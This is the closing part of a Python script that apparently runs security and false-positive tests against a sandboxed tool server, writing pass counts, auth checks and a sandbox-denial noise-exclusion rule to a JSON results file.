            "passed": sum(oks),
            "total": len(oks),
            "false_positives": len(oks) - sum(oks),
            "auth_valid": auth_valid,
            "server_saw_real_key": server_saw_real_key,
            "filtered_sb_count": len(ev["filtered_sandbox_denied"]),
            "errors": [resp_text(r)[:120] for r in resps[2:] if r["result"].get("isError")],
        }

    return out


def main() -> int:
    out_path = pathlib.Path(sys.argv[1]) if len(sys.argv) > 1 else pathlib.Path("/tmp/stage6_63_results.json")
    with tempfile.TemporaryDirectory(prefix="pb_s6_63_") as td:
        tmp = pathlib.Path(td)
        sec = run_security_m1_to_m10(tmp)
        norm = run_normal_fp_and_degradation(tmp)
        reset_fixtures()
    payload = {
        "generated_at": time.strftime("%Y-%m-%dT%H:%M:%S%z"),
        "baseline_noise_rule": "exclude sandbox_denied where (path matches ^(?:/proc/\\d+/(?:maps|cgroup)|/proc/version_signature)$ and blockers == ['fs.read_file']) OR (path == '/usr/lib/python3/dist-packages' and blockers == ['fs.read_dir'])",
        "section_6_3_1_stdio": sec,
        "section_6_3_2_normal": norm,
    }
    out_path.write_text(json.dumps(payload, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
    print(f"Wrote {out_path} ({out_path.stat().st_size} bytes)")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
